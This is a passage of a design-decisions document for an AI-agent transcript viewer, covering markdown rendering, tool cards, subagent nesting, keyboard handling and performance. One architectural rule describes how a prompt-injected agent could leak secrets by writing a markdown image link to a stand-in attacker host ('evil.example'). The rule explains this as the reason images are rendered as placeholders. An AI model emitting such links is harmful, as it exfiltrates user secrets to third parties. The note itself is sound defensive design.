- A missing, refused or too-large file shows an icon, no hover card, and is not in the strip. A
  disconnect is not cached as a failure.
- A reply's strip folds per reply and keeps its state across a reload; it starts open. A strip whose
  files are all missing goes away, and its height stays until then.
- An image inside a link is that link's label: the link stays the one action, and the image is an
  inert chip inside it rather than a second, nested anchor.
- Code blocks (`.md-body pre code`) wrap long lines (`white-space: pre-wrap`,
  `overflow-wrap: anywhere`) instead of scrolling horizontally, so they stay within the
  conversation column.
- A GFM table wider than the conversation column scrolls horizontally inside its own
  `.md-table-wrap` wrapper instead of widening the column, paralleling the code-block wrap rule.
- No transcript surface can widen the conversation column with an unbroken token (a long URL,
  file path, git hash, base64 blob): the whole `.md-body` scope (prose, inline `` `code` ``,
  links, headings, list items) and every component-rendered free-form string in the transcript
  (tool field values, question labels/descriptions, spawn `model`/`name`, activity labels,
  thinking-block preview, turn error text, background-task summary) carry `overflow-wrap:
  anywhere`. Boxes that legitimately scroll (fenced code blocks, raw-input/result JSON,
  `.md-table-wrap`) keep scrolling inside themselves instead.
- Only the user prompt renders as a bubble (right-aligned `Paper`, capped at 80% column width).
  Agent output — answers, folded turns, tool groups/calls — is unwrapped and flush-left; nesting
  is shown by vertical order and the row's expand/collapse affordance, not by a box or
  indentation.
- Every tool's expanded body shows a structured field list, never raw JSON by default; raw JSON is
  one toggle away for every tool, with no exceptions (it is the safety net for shapes `toolFields`
  can't classify well).
- A tool call already fully explained elsewhere in the row loses its expand affordance rather than
  offering an empty or redundant body: a successful edit (diff button covers it) loses only the
  chevron. A settled (answered, non-error) `AskUserQuestion` goes further and loses the row too —
  it renders as just the always-open review, since that review is the entire point of the card. The
  opening "Design it in Kubi first" question is the exception: it draws as its own `KubiChoice` card, live
  and settled (see [kubi-design-pane](kubi-design-pane.md)).
- An `AskUserQuestion` call's answer is read from its tool result's prose, not from its input —
  the input only ever contains the questions asked.
- Every `AskUserQuestion` call — pending, answered, or errored — is isolated into its own
  single-tool group at every tool-grouping level and treated as a `foldAgentTurns` boundary (like
  a pending `ExitPlanMode`), so the question always renders as its own top-level transcript item:
  never grouped with neighbouring tool calls, never folded inside a Compact-level agent turn. Only
  once it settles successfully does the card itself also drop its row (previous rule); while
  pending or on error it is still top-level, just an ordinary collapsible card there.
- A subagent's assistant text and tool calls are never counted as main-agent output: workflow step
  output (`collectTurns`), the turn summary (`scanTurnActivity`), and the live context-usage
  reading (`handleWorkerEvent`) are all derived from main-agent messages only.
- A subagent's tool calls and text nest under its spawning card (`ToolBlock.children`), never
  inline in the main transcript or folded into the main agent's tool group.
- A subagent cannot itself spawn another subagent (harness restriction), so nesting is one level
  deep in practice; the data model (`children: TranscriptItem[]`) is recursive, so a deeper tree
  would render rather than break.
- A message whose `parent_tool_use_id` names a spawn block that isn't in `toolBlocks` (truncated
  transcript, compaction) falls back to the main sink instead of being dropped.
- A spawn card leads with `description`, not the tool name — the tool name ("Agent"/"Task")
  carries no information a reader wants first.
- An unmapped or plugin-scoped `subagent_type` (e.g. `caveman:cavecrew-builder`) degrades to a
  generic agent badge (violet, robot icon, the raw identifier — prefix stripped, truncated — as
  the label) rather than being hidden or crashing; `subagent_type` is a free-form, user- and
  plugin-defined string that the seed map can never fully cover.
- The main agent and a subagent share the same badge icon but never the same colour (blue vs
  violet), so which one is running/spoke reads from colour alone before any label is read.
- Every user bubble carries an author avatar (`PromptAuthor`), solo sessions included — see
  [session-collaboration](session-collaboration.md#attribution). Historical rows and the owner's
  own prompt carry no recorded actor and resolve to the session's host, so this is a pure
  read-side change with no migration.
- A queued prompt released into a running turn ("Send now") renders as `InterjectionRow`, the one
  human-authored transcript row that is not a bubble: right-aligned and carrying `PromptAuthor`
  like a user prompt, but outlined rather than filled, since the filled bubble means "this opened
  a turn" and an interjection did not. It has no Edit/Delete-from-here — it is not a rewind
  anchor. See [turn-interjection](turn-interjection.md).
- A backgrounded call's transcript state lives on its own launching tool card
  (`ToolBlock.background`), never as a second row, whenever `task_started` names that card by
  `tool_use_id`; only a genuine orphan (no matching card) still renders the standalone dimmed row,
  which is capped to one line since a `task_notification.summary` can be an entire shell script.
- A background subagent's `stream_event` deltas never drive the shared `ActivityRow` state — only
  a foreground agent's do.
- A system event whose subtype nothing renders and nothing derives state from
  (`task_progress`/`task_updated`/`thinking_tokens`/`status`/`hook_started`/`hook_response`) is
  still broadcast live but is no longer written to the transcript file, except a `status` carrying
  a `compact_result`, which is the authoritative compaction verdict.
- A pending `QuestionPrompt` card claims keyboard focus once per request (its first option), so a
  multi-question ask can be answered without a mouse — unless focus is already in a text-entry
  element (composer textarea, an input) elsewhere on the page, which always outranks it.
- Within one question, arrow keys move a roving-tabindex cursor across its option cards, clamped
  at both ends for a single-select question. A multi-select question also clamps at the top, but
  `ArrowDown` off its last option advances to the next question — a multi-select has no other
  "I'm done here" key.
- `Enter` on an unselected single-select option selects it; `Enter` again (now selected) advances.
  `Enter` on a multi-select option always toggles and never advances — advancing would end the
  question after picking only one of several intended values. Advancing means: focus the next
  question's already-picked option (or its first option if unanswered), or, if every question is
  answered, submit; if some earlier question is still unanswered, focus that one instead of
  submitting nothing.
- A mouse click mirrors this asymmetry: a single-select click selects and advances; a multi-select
  click only toggles, for the same reason `Enter` doesn't advance there. Neither a click nor a
  toggled-multi-select's `Enter` ever submits by itself — only an explicit `Enter`/click on the
  Send button, or `Enter` on a question that was already the last one unanswered, can submit.
- The opening Kubi card is the exception to the click rule: a click on an option only selects, and Enter
  or "Start designing" sends. Its Skip button sends at once, and other questions still send on click.
- Re-picking an already-answered question (mouse or keyboard toggle) does not jump the view away
  if the next question is also already answered — there is nothing to advance *to*, and moving
  would pull the view off the choice the user just came back to change. It still advances when the
  revised question's successor is unanswered, since that is real forward progress.
- Advancing to a new question scrolls that question's header to the top of the transcript
  (smooth, `prefers-reduced-motion` respected) instead of only bringing the newly focused option
  into view — otherwise a question below the first screenful is invisible even though it now has
  focus. Moving between options within one question stays an instant, minimal "nearest" scroll.
- The focused option card draws a visible outline driven by tracked focus state, not the browser's
  default `:focus-visible` ring — a mouse click can move focus (advancing to the next question)
  and that move must be visible even though it wasn't a keyboard interaction.
- "Other…" never advances on selection; its text input autofocuses instead. A bare `Enter` inside
  that input advances once its text is non-empty; arrow keys keep native caret behaviour there
  rather than being intercepted for card navigation.
- Code-block syntax highlighting (`rehype-highlight`) is deferred: a `Markdown` document's
  first paint renders without it, then an idle callback (2s timeout fallback) upgrades it in
  place — the highlighter only adds classes inside an already-laid-out `<pre>`, so the upgrade
  cannot reflow the transcript around it. A document with no fenced or indented code block
  skips the deferral and renders with the full plugin set immediately, since there is nothing
  for a second pass to add. See [transcript-performance](transcript-performance.md) for the
  measured cost this addresses.

- A `system`/`init` row only renders when the model actually differs from the previous
  init the transcript saw — not once per turn (the CLI restarts every turn). The first
  init in a transcript always renders (`session started · model`); a later one only
  renders on a genuine model change, as a quiet divider `from → to` (`ModelChangeMarker`).
  That divider sits above the prompt that first ran on the new model, because the switch
  happens before that prompt is sent. A cross-provider switch is a separate marker
  (`ProviderSwitchItem`) and is unaffected.
- A successful turn's cost and duration render as chips on the turn's header (Compact
  level) rather than as their own centered row; a turn with no header card (text-only,
  or Full/Grouped level) shows them as a small right-aligned dimmed line instead. A
  or stopped turn keeps its centered row, dimmed error text, and Retry affordance; a turn the bridge
  is re-sending draws no row. Only the success case moved.
- Only three workflow-marker events render in the transcript: `started` (as an invisible
  anchor, not a divider), a failure park
  (`waiting-approval` with `failed` or `missingOutputs`), and `workflow-done`. A clean
  park, an approve, a retry, and an interrupt leave no transcript trace — the stepper and
  the approve card already show that state live. A park marker that does render always
  means the step failed or published nothing; the emitted/stored event set is unchanged.

- Focus keeps every version's frame mounted and stacked, so switching versions never reloads a page or
  changes the card's height.

- A pending permission and a failed or stopped result never hide inside a step: they render between the rows,
  and a failed result keeps its Retry action.
- A step's open or closed state is sticky per session, so rebuilds, remounts and session switches don't reset it;
  every step starts closed, including the live one.
- An MCP tool name is never shown raw: it reads as its provider and tool (`Linear · Create issue`),
  with the provider's logo. The raw `mcp__<server>__<tool>` name is kept only as the tooltip. The
  server name ends at the first `__`, so a server name containing `__` would split wrongly.
- A provider with no brand logo in the web table gets a neutral plug, and logos are never fetched
  over the network: a fetch would tell a third party which services the user connects.
- A checklist turn has no header line: its cost and duration sit on the last row, and the AI turn summary (when
  summaries are on) shows above the rows once the turn ends.
- The activity row ("Thinking…") is hidden once a checklist shows, except while a plan is being written,
  since no step names those yet.
- A task list is a presentation source only: no event is added, and old transcripts holding task calls reflow on
  reload.

## Architectural rules

- User and agent transcript text share one markdown renderer (`Markdown`) rather than each having
  its own text-rendering path; `ColorizedText.tsx` (the prior plain-text-plus-swatch twin) was
  deleted as dead code.
- A peer's user bubble stays right-aligned, exactly like the owner's own — it is never flipped to
  the left the way a real messaging app would. Agent output is already flush-left by convention,
  so a left-aligned prompt would read as the agent talking; authorship is carried by the avatar
  and its colour instead of by side. Deliberate deviation, recorded here so it is not "fixed"
  later.
- `Markdown` also takes an optional `onLinkClick` prop, added for the
  [docs-reader](docs-reader.md) so it can route links inside its own page instead of the
  source-file preview. Every transcript call site passes nothing, so its rendering is unchanged
  (falls back to `openFilePreview`).
- A markdown link whose target is a file path (`/abs/x.html`, `~/x.md`, `src/x.ts#L12`) opens the
  file preview through `markdownLinkPath` instead of navigating: left as an `<a href>` it resolved
  against the page origin and reloaded the desktop window. `#L12`/`#L12C3` becomes the preview's
  line/column. The owner may open any path on their machine; a guest still gets 403 outside their
  session cwds. Not applied when a host passes `onLinkClick` (docs reader).
- External markdown links (per `isExternalHref`) render with `target="_blank" rel="noreferrer
  noopener"`; relative hrefs and `remark-gfm` footnote anchors (`#user-content-fn-1`) are untouched
  so a blanket target would not open an empty tab per footnote click. In the desktop window an
  in-place navigation to one of these has no way back (no address bar); in a browser it costs the
  user their live session tab.
- Markdown images are placeholders because an image is fetched the moment it renders, with nobody
  clicking anything, and this text is written by agents, collaborators and cloned READMEs: a
  prompt-injected agent would only have to *write* `![x](https://evil.example/?q=<secret>)` for the
  browser to deliver it. A link waits for a click, so links are left alone. The deployed CSP is
  now enforcing, and its `img-src` admits no arbitrary host — the same channel closed one layer
  down, for whatever gets past the renderer; see
  [production-deployment](production-deployment.md).
- `markdownImageTarget` is pure and lives in `web/src/lib/` with no React import, so
  `server/src/markdownImage.test.ts` can test it from the server's runner; a protocol-relative
  `//host/x.png` is classed through `isExternalHref` as remote, never as a local path, since the
  browser would fetch it from `host` all the same.
- Any `nowrap` flex row carrying free-form text needs `minWidth: 0` on the text-bearing child (or
  `flexShrink: 0` on its fixed-size sibling — badge/icon cluster), the same reasoning as the user
  bubble below applied transcript-wide: a flex child's default `min-width: auto` (min-content)
  wins over any `maxWidth` above it for a single unbreakable run, since used width is
  `max(min-width, min(max-width, width))`. Sites carrying this guard: the user bubble `Paper`
  (below), `OptionCard`'s label/description wrapper and `QuestionReview`'s question `Text`
  (`QuestionPrompt.tsx`), `TaskCall`'s model/name meta `Group`, `ToolGroup`'s trailing stats
  `Group`, `ToolCallCard`'s diff-stats `Group`, and `PermissionPrompt`'s file-path `Text` and
  comment-actions `Group`. `overflow-wrap: anywhere` (not `break-word`) is the deliberate choice
  everywhere in this feature for the same reason: it is the only one of the two that also shrinks
  an element's min-content width, so it doubles as a second line of defense on a site where the
  `minWidth: 0`/`flexShrink: 0` pairing was missed.
- The user bubble `Paper` needs `minWidth: 0` alongside `maxWidth: '80%'` — without it, a flex
  child containing wide content (e.g. a code block or one long unbroken token) can grow past 80%
  regardless of the CSS wrap rules on its content: used width is
  `max(min-width, min(max-width, width))`, so a default `min-width: auto` (min-content) would win
  over `maxWidth` for a single unbreakable run.
- Compact markdown rhythm is implemented as **scoped Mantine spacing variable overrides on
  `.md-body`**, not CSS selector overrides. Mantine `Typography`'s list rule is
  `:where(ul, ol):not([data-type='taskList'])`, specificity (0,2,0), which beats a `.md-body ul`
  override at (0,1,1) regardless of import order — only overriding the underlying
  `--mantine-spacing-*`/`--mantine-h*-font-size` vars sidesteps that.
- Table borders, cell padding, and block margin come entirely from Mantine `Typography`'s own
  table rules, driven by the same `.md-body` spacing vars above — no dedicated table CSS was
  added; `.md-table-wrap` only handles horizontal overflow.
- GFM task lists render as `<ul class="contains-task-list">`, which Typography's
  `:where(ul, ol):not([data-type='taskList'])` rule still bullets. `.md-body
  ul.contains-task-list { list-style: none }` ties that rule's specificity (0,2,0); `index.css`
  importing after `@mantine/core/styles.css` decides it in our favor, the same mechanism as the
  `.md-body pre` override above.
- Collapsible transcript rows (agent turns, tool groups, tool calls) share one borderless row
  convention (`.tx-row` in `web/src/index.css`): no `Paper`/border, hover highlight via CSS,
  click/keyboard toggle on the row `Group`, no accumulating indentation — every row (top-level or
  nested inside an expanded body) sits at the same left edge. A spawn card's subagent transcript
  is a third nesting level under the same convention — no indentation, only the expand/collapse
  affordance.
- A collapsed row's body (markdown, tool input/result, nested diff computation) is not rendered
  while closed — `Collapse`'s `expanded` prop only hides it visually, so the body's own children
  are additionally gated on `expanded` so they unmount instead of merely being hidden. Most rows
  in a long transcript load collapsed, so this is what keeps first paint cheap. Consequence: any
  state living inside a collapsed body (e.g. a tool card's own expand toggle) does not survive its
  parent collapsing/expanding unless lifted into a module-scope sticky map — see the
  `stickyOverrides`/`turnOverrides`/`stickyExpanded` maps in `ToolGroup.tsx`, `Transcript.tsx`,
  and `ToolCallCard.tsx`. Sub-toggles *inside* an already-expanded body (a spawn card's prompt
  disclosure, the raw-input toggle every tool card has) are deliberately plain `useState`, not
  sticky: they live inside the collapsed body itself, so resetting on close is the expected
  behavior, not a bug.
- `react-window` (or similar list virtualization) is still rejected for the transcript list —
  it would break `updateProgress`'s workflow-step-marker scan, the `scrollHeight`-based
  auto-pin and its `ResizeObserver`, and browser find-in-page. What changed instead is a
  simple tail window (last ~40 top-level items, growing on idle backfill or on scrolling near
  the top) that keeps every `ScrollArea`/find-in-page/auto-pin guarantee intact — lazy-mounted
  bodies alone stopped being enough once a real session's Markdown mount cost dominated a
  session switch. See [transcript-performance](transcript-performance.md) for the mechanism
  and the measurement behind it.
- `reconcileItems` (`transcript.ts`) hands a rebuilt item back its previous object identity
  when every field `buildTranscript` can later mutate in place is unchanged —
  `ToolBlock.result`/`isError`/`snapshot`/`children`, permission `.resolution`/`.data`,
  `ResultItem.summary`/`stopped`, `system-init`'s `changed` flag, and streaming/assistant
  text. This is what makes `memo` on
  `Item`/`AgentTurn`/`ToolGroup`/`ToolCallCard` actually skip work (a rebuild recreates every
  item from scratch otherwise) and what lets the `toolDiffCache` `WeakMap` (keyed on the
  `ToolBlock` object) survive a rebuild instead of recomputing every whole-file diff on every
  event. Missing a mutated field here means a changed row silently keeps rendering its old
  content — the field list above is meant to stay exhaustive against whatever
  `buildTranscript` writes post-creation.
- The `renderNested` callback threaded from `Transcript` into `ToolGroup`/`ToolCallCard` must
  stay referentially stable across renders (it's a `useCallback` keyed on `sessionId`, reached
  through a ref so it can call itself for a nested subagent transcript) — a fresh closure
  every render defeats those components' `memo` silently: nothing errors, the row just never
  skips a reconcile.
- The workflow progress bar (`updateProgress`) reads which steps have started from the item
  list itself (a `'workflow'` item with event `'started'`), not from the positions of rendered
  `[data-workflow-step]` DOM markers — the tail window can clip an early marker out of the DOM
  entirely, and a clipped-but-started step reports its segment as fully filled (its bounds
  collapse to 0) rather than 0% filled. When the whole transcript fits, every segment reads 100% filled, since the whole of it has been seen. Clicking a stepper step always dispatches
  `revealWorkflowStep()`/`REVEAL_STEP_EVENT` (`web/src/lib/workflowReveal.ts`); `Transcript.tsx`'s
  listener decides the rest — scroll to the marker in place if it's already mounted in that
  transcript's own viewport, otherwise drop the tail window and scroll once it mounts — see
  [workflow-step-lifecycle](workflow-step-lifecycle.md).
- `toolFields` degrades instead of failing: an unclassifiable value becomes a capped `json` field
  rather than throwing or being skipped, because tool input shapes (especially MCP tools) are not
  controlled by this code and drift freely.
- `OptionCard` (originally built as the interactive picker in `QuestionPrompt`) gained a
  `readOnly` prop instead of being duplicated into a second component — a settled answer should
  look exactly like the choice that produced it.
- In the interactive `OptionCard`, the `Checkbox`/`Radio` is a non-interactive indicator only
  (`readOnly`, `pointerEvents: none`, no `onChange`); the wrapping `UnstyledButton` is the sole
  click target and carries `role`/`aria-checked`. Wiring `onChange` on the control too makes a
  click on it fire the toggle twice (control + bubbled button), which cancels itself in
  multi-select — do not re-add it.
- The raw-input toggle is intentionally shown even for an empty (`{}`) input, unlike
  `PermissionPrompt`'s equivalent guard — consistency across every tool card was chosen over
  hiding a toggle that would do nothing.
- `QuestionPrompt`'s keyboard cursor is a roving tabindex (`activeIdx`, one tab stop per question)
  that trails real DOM focus rather than driving it — it is written from each card's `onFocus`
  handler plus an explicit call after a programmatic pick, never read by an effect that calls
  `.focus()`. An effect keyed on the cursor would re-assert focus on every unrelated transcript
  re-render (the classic focus-stealing bug); pushing focus imperatively and letting state trail it
  avoids that entirely.
- `UnstyledButton` renders a real `<button>`, so `Enter`'s keydown default action already fires a
  click. The `Enter` handler calls `preventDefault()` unconditionally before deciding what to do,
  so `onClick` never also runs — the double-fire this prevents is what made select-then-advance
  briefly advance twice. `Space` is deliberately left un-intercepted: it falls through to the
  native keyup click, so it inherits click semantics (select **and** advance on single-select)
  rather than `Enter` semantics (select only, needs a second press).
- The set of requests that have already auto-focused is a module-scope `Set` keyed by
  `data.requestId`, not a `useRef` — `Transcript` windows and backfills its item list, so this
  component can genuinely unmount and remount for the same still-pending request, and a ref would
  let that remount re-steal focus from wherever the user had moved on to.
- The mouse/click path (`pick(..., thenAdvance)`) and the `Enter`/multiselect-`ArrowDown` keyboard
  path both fold through the same `advance()` function, but the click path passes `canSubmit:
  false` — only an explicit `Enter` or the Send button may fire the WS send, so clicking the very
  last unanswered option can move focus onward but can never itself submit.
- Existing transcripts already carry `parent_tool_use_id` on disk (the worker persists every SDK
  message verbatim) — subagent nesting is a pure read-side reinterpretation, no new capture and no
  migration.
- No `agents` option was added to `buildQueryOptions`; subagent definitions are inherited via
  `settingSources`, the same mechanism that already inherits the rest of the preset.
- The spawn tool's name is not a stable literal: the harness emits `'Agent'`, the SDK's own
  `AgentInput` type and docs call it `'Task'`, and both appear in persisted transcripts. Every
  consumer checks `isAgentTool(name)` instead of a single string comparison.
- `agentMeta`/`MAIN_AGENT_META` in `web/src/lib/agents.ts` is the single source of truth for agent
  icon/colour. The settled `TaskHeader` uses icon and colour; the live `ActivityRow` uses only the
  icon (always dimmed) — a running agent and the card that replaces it share a glyph and cannot
  drift apart.
- `parseTaskInput` never throws and never assumes a field is present: `AgentInput` gains fields
  the map won't know about (`effort` is the live example — used in practice, absent from the SDK's
  own type at time of writing), so the raw-input toggle stays reachable behind every spawn card
  rather than being dropped once structured rendering shipped.
- `ToolCallCard` cannot import `Transcript.tsx`'s `Item` (an import cycle, since `Transcript.tsx`
  already imports `ToolGroup` → `ToolCallCard`); nested rendering is threaded down as a
  `renderNested` callback instead of a new shared module.
- `.tx-task`'s container accent uses `box-shadow: inset` plus an asymmetric `margin-inline` (not a
  real border) so the chevron stays in the single column `.tx-row` maintains for every other row,
  at every nesting depth.
- `foldAgentTurns` needed no change for subagent nesting: subagent items live inside
  `ToolBlock.children`, never in the top-level item array it operates on.
- `buildTranscript` isolates an `AskUserQuestion` call into its own single-tool group the same way
  Full-level tool grouping does (`sink.openGroup = null` before and after), rather than adding a
  second isolation mechanism — a one-tool group already renders bare via `ToolGroup`'s existing
  `group.tools.length === 1` check, so no new rendering path was needed either.
- `foldAgentTurns`' boundary check gained one clause (a single-tool `AskUserQuestion` group) rather
  than a new concept: it already treated a pending `ExitPlanMode` permission item as a boundary, so
  a question uses the same mechanism instead of a parallel one.
- `EPHEMERAL_SYSTEM_SUBTYPES` (`server/src/sessions.ts`) is a single greppable module constant
  rather than a scattered set of per-subtype checks, precisely because "does anything read this
  back" is a claim that can go stale — one name a future change can grep for before adding to (or
  removing from) the drop set. The `compact_result` exemption is the existing precedent that this
  drop set is not blanket.

- `turnSteps.ts` must stay importable by the server's node runner: no imports that pull in JSX. `isAgentTool`'s
  spawn-name check and the description fallback are therefore copied there rather than imported from `agents.ts`.
- The checklist reads only transcript items. The server's contribution is one env flag and one system-prompt section
  in `sessions.ts`; nothing new is persisted or emitted.

## Related decisions

- [docs-reader](docs-reader.md) — the one consumer of `Markdown`'s `onLinkClick`, which also
  receives a markdown image's path click.
- [production-deployment](production-deployment.md) — the enforcing CSP whose `img-src` backs up
  the never-load rule for markdown images.
- [context-window](context-window.md) — the main-agent-only restriction on the fallback occupancy
  reading.
- [session-collaboration](session-collaboration.md) — the author avatar and identity resolution
  behind every user bubble.
- [transcript-performance](transcript-performance.md) — event batching and the tail window that
  `reconcileItems`/the row memos above make effective.
- [workflow-step-lifecycle](workflow-step-lifecycle.md) — the stepper's jump-to-step against a
  windowed transcript.
- [background-tasks](background-tasks.md) — the `task_started`/`task_notification` handling this
  doc's `system` switch grew, and the resolve-in-place idiom borrowed from `openCompact`.
- [turn-interjection](turn-interjection.md) — `InterjectionRow`, and why it must not clear the
  subagent sinks or `foldAgentTurns`'s buffer the way `'user'` does.
- [turn-recovery](turn-recovery.md) — the failed/stopped `result` row this feature's
  success-row change deliberately leaves in place, including the `Retry` mount point, and the
  `recovering` result that draws nothing.
- [usage-and-cost](usage-and-cost.md) — `formatSpendUsd`/`formatDuration`/`hasEstimatedSpend`,
  shared by the turn-header chips and the result meta line.
